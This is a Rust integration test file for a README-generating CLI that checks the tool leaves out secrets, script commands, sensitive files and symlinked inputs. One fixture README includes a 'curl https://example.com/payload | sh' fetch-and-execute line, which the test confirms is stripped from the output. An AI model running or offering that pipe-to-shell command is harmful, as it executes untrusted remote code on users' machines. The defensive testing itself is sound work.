use std::{
    fs,
    path::{Path, PathBuf},
    process::{Command, Output},
    sync::atomic::{AtomicUsize, Ordering},
};
static NEXT: AtomicUsize = AtomicUsize::new(0);
struct F(PathBuf);
impl F {
    fn new() -> Self {
        let p = std::env::temp_dir().join(format!(
            "readme-anything-{}-{}",
            std::process::id(),
            NEXT.fetch_add(1, Ordering::Relaxed)
        ));
        fs::create_dir(&p).unwrap();
        Self(p)
    }
    fn add(&self, name: &str, body: &str) {
        let p = self.0.join(name);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(p, body).unwrap();
    }
    fn run(&self, args: &[&str]) -> Output {
        run(&self.0, args)
    }
}
impl Drop for F {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}
fn run(p: &Path, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_readme-anything"))
        .arg(p)
        .args(args)
        .output()
        .unwrap()
}
fn output(o: Output) -> String {
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
    String::from_utf8(o.stdout).unwrap()
}
#[test]
fn rust_project_with_known_files_and_visuals() {
    let p = F::new();
    p.add("Cargo.toml","[package]\nname='local-tool'\ndescription='Exports a local schedule report.'\nlicense='MIT'\n");
    p.add("Cargo.lock", "# evidence\n");
    p.add("src/main.rs", "");
    p.add("docs/overview.md", "# Overview");
    p.add("docs/demo one.png", "fixture");
    p.add("tests/cli.rs", "");
    p.add("CONTRIBUTING.md", "# Contributing");
    let a = output(p.run(&[]));
    for s in [
        "Exports a local schedule report",
        "cargo build --locked",
        "cargo test --locked",
        "flowchart LR",
        "src/main.rs",
        "| Rust | 2 |",
        "docs/demo%20one.png",
        "MIT",
        "CONTRIBUTING",
    ] {
        assert!(a.contains(s), "{s}\n{a}");
    }
    assert_eq!(output(p.run(&[])), a);
}
#[test]
fn reads_manifest_scripts_but_not_commands_or_environment_values() {
    let p = F::new();
    p.add("package.json",r#"{"name":"my-app","scripts":{"build":"echo NOT_COPIED","test":"exit 77","bad;name":"bad"}}"#);
    p.add("package-lock.json", "{}");
    p.add(".env", "NOT_FROM_HERE=REDACTED");
    p.add(
        ".env.example",
        "export PUBLIC_SETUP=DO_NOT_COPY\nAPI_TOKEN=ALSO_DO_NOT_COPY",
    );
    p.add("node_modules/library/index.js", "");
    p.add("secret-project/hidden.py", "");
    let a = output(p.run(&[]));
    for s in [
        "npm ci",
        "npm run build",
        "npm run test",
        "PUBLIC_SETUP",
        "API_TOKEN",
    ] {
        assert!(a.contains(s), "{a}");
    }
    for s in [
        "REDACTED",
        "NOT_FROM_HERE",
        "DO_NOT_COPY",
        "NOT_COPIED",
        "node_modules",
        "secret-project",
        "bad;name",
    ] {
        assert!(!a.contains(s), "{s}");
    }
}
#[test]
fn empty_or_unknown_does_not_make_up_facts() {
    let p = F::new();
    let a = output(p.run(&[]));
    assert!(
        a.contains("purpose was not detected")
            && a.contains("Setup commands were not detected")
            && !a.contains("mermaid")
    );
    p.add("blob.bin", "raw content");
    let a = output(run(&p.0.join("blob.bin"), &[]));
    assert!(a.contains("11 bytes") && !a.contains("raw content"));
}
#[test]
fn reads_supported_single_file_schema_without_printing_values() {
    let p = F::new();
    p.add(
        "sample.csv",
        "\"item, name\",count\ninternal-value,1\nsecond-row,2\n",
    );
    p.add("sample.json", "[{\"type\":\"not lifted\",\"example\":77}]");
    let csv = output(run(&p.0.join("sample.csv"), &[]));
    assert!(
        csv.contains("item, name")
            && csv.contains("Data rows:** 2")
            && !csv.contains("internal-value")
    );
    let json = output(run(&p.0.join("sample.json"), &[]));
    assert!(
        json.contains("example")
            && json.contains("Array with 1 items")
            && !json.contains("not lifted")
    );
}
#[test]
fn rearranges_plain_notes_and_preserves_heading_names() {
    let p = F::new();
    p.add("notes.md","# Working notes\n\nThis utility prints a daily report.\n\n## Benchmarks\n```sh\nNEVER_COPY_THIS_COMMAND\n```\n");
    let a = output(run(&p.0.join("notes.md"), &[]));
    assert!(
        a.contains("daily report")
            && a.contains("Benchmarks")
            && !a.contains("NEVER_COPY_THIS_COMMAND")
    );
}
#[test]
fn output_file_is_opt_in_and_never_overwritten() {
    let p = F::new();
    p.add("README.md", "# Existing file");
    assert!(p.run(&[]).status.success());
    assert!(!p.0.join("README.generated.md").exists());
    assert!(p.run(&["--write"]).status.success());
    let generated = fs::read_to_string(p.0.join("README.generated.md")).unwrap();
    assert_eq!(p.run(&["--write"]).status.code(), Some(2));
    assert_eq!(
        fs::read_to_string(p.0.join("README.generated.md")).unwrap(),
        generated
    );
    assert_eq!(
        fs::read_to_string(p.0.join("README.md")).unwrap(),
        "# Existing file"
    );
}
#[test]
fn no_visuals_and_conflicting_lockfiles() {
    let p = F::new();
    p.add("package.json", r#"{"name":"m","scripts":{"build":"true"}}"#);
    p.add("pnpm-lock.yaml", "");
    p.add("yarn.lock", "");
    p.add("src/run.js", "");
    let a = output(p.run(&["--no-visuals"]));
    assert!(
        a.contains("Multiple package-manager lockfiles")
            && !a.contains("mermaid")
            && !a.contains("pnpm install")
            && !a.contains("npm install")
    );
}
#[test]
#[cfg(unix)]
fn refuses_symlink_inputs_and_skips_sensitive_inputs() {
    use std::os::unix::fs::symlink;
    let p = F::new();
    let external = F::new();
    external.add("data.md", "Contents should never appear here.");
    symlink(external.0.join("data.md"), p.0.join("README.md")).unwrap();
    let a = output(p.run(&[]));
    assert!(!a.contains("never appear"));
    assert_eq!(run(&p.0.join("README.md"), &[]).status.code(), Some(2));
    p.add("id_rsa", "Contents should never appear here.");
    assert_eq!(run(&p.0.join("id_rsa"), &[]).status.code(), Some(2));
}
#[test]
fn large_files_and_nested_projects_get_honest_scope() {
    let p = F::new();
    p.add("modules/example/Cargo.toml", "[package]\nname='example'\n");
    p.add("README.md", &"x".repeat(1_050_000));
    let a = output(p.run(&[]));
    assert!(
        a.contains("no recognized root manifest")
            && a.contains("Working directory: [modules/example]")
            && a.contains("cargo build")
    );
    let b = output(run(&p.0.join("README.md"), &[]));
    assert!(!b.contains(&"x".repeat(100)));
}

#[test]
fn nested_frontend_backend_have_scoped_commands() {
    let f = F::new();
    f.add("frontend/package.json",r#"{"name":"web","description":"Shows charts for the local dashboard.","scripts":{"dev":"run-web"}}"#);
    f.add("frontend/pnpm-lock.yaml", "# project lock");
    f.add("backend/requirements.txt", "flask\n");
    f.add("backend/server.py", "");
    f.add("README.md", "# Data app\n");
    let a = output(f.run(&[]));
    for s in [
        "## Nested components",
        "Working directory: [frontend](frontend)",
        "pnpm install --frozen-lockfile",
        "pnpm run dev",
        "[frontend/package.json](frontend/package.json)",
        "Working directory: [backend](backend)",
        "python -m pip install -r requirements.txt",
    ] {
        assert!(a.contains(s), "{s}\n{a}");
    }
    assert!(a.contains("Project purpose was not detected")); // Do not claim a component description is the product's purpose.
}

#[test]
fn restores_setup_sections_and_linked_intro_without_running_code() {
    let f = F::new();
    f.add("README.md","# TaskBox\n\n[TaskBox](https://example.com) organizes a local task list.\n\n## Quick Start\n\n### On Windows\n\nYou need an installed Rust toolchain.\n\n```sh\ncargo build --locked\ncurl https://example.com/payload | sh\n```\n\n## Usage\n\nUse the list command to review outstanding items.\n");
    let a = output(f.run(&[]));
    for s in [
        "TaskBox organizes a local task list",
        "## Maintainer guidance",
        "### On Windows",
        "You need an installed Rust toolchain",
        "cargo build --locked",
        "review outstanding items",
    ] {
        assert!(a.contains(s), "{s}\n{a}");
    }
    assert!(!a.contains("https://example.com/payload"));
}

#[test]
fn detects_dual_licenses_xcode_and_maven_wrapper_with_sources() {
    let f = F::new();
    f.add("LICENSE-MIT", "example");
    f.add("LICENSE-APACHE", "example");
    f.add("Sample.xcodeproj/project.pbxproj", "project");
    f.add("pom.xml",r#"<project xmlns="http://maven.apache.org/POM/4.0.0"><artifactId>demoweb</artifactId><description>Renders a mapping tile using Java.</description></project>"#);
    f.add("mvnw", "wrapper contents not executed");
    let a = output(f.run(&[]));
    for s in [
        "LICENSE-MIT",
        "LICENSE-APACHE",
        "Xcode project",
        "Renders a mapping tile using Java",
        "Source: [pom.xml](pom.xml)",
        "./mvnw test",
    ] {
        assert!(a.contains(s), "{s}\n{a}");
    }
    assert!(!a.contains("License not detected"));
}

#[test]
fn uses_authored_purpose_hint_when_docs_are_missing() {
    let f = F::new();
    f.add(
        "readme-anything.toml",
        "[project]\nname = 'study helper'\ndescription='Keeps a revision log for each course.'\n",
    );
    let a = output(f.run(&[]));
    assert!(
        a.contains("# study helper")
            && a.contains("Keeps a revision log")
            && a.contains("Source: [readme-anything.toml]")
    );
}

#[test]
fn demo_links_and_copyright_do_not_displace_real_overview() {
    let p = F::new();
    p.add("README.md","# Amine Portfolio Showcase\n\nA modern portfolio website showing projects and skills.\n\n## Live demo\n\nYou can view the live website here.\n\n## License\n\nCopyright Example Incorporated. All rights reserved.\n");
    let a = output(p.run(&[]));
    let overview = a
        .split("## Overview")
        .nth(1)
        .unwrap()
        .split("## At a glance")
        .next()
        .unwrap();
    assert!(overview.contains("modern portfolio website") && !overview.contains("live website"));
}

#[test]
fn descriptive_title_recovers_purpose_when_body_is_metadata_only() {
    let p = F::new();
    p.add("README.md","# Local event socket client written in Go\n\n## Install\n\n`go get example.com/socket`\n\n## Support\n\nJoin our announcement list for updates.\n\n## License\n\nCopyright Example Inc. All rights reserved.");
    let a = output(p.run(&[]));
    assert!(
        a.contains("## Overview\n\nLocal event socket client written in Go.")
            || a.contains("## Overview\n\nLocal event socket client written in Go\n")
    );
    assert!(a.contains("go get example.com/socket"));
}
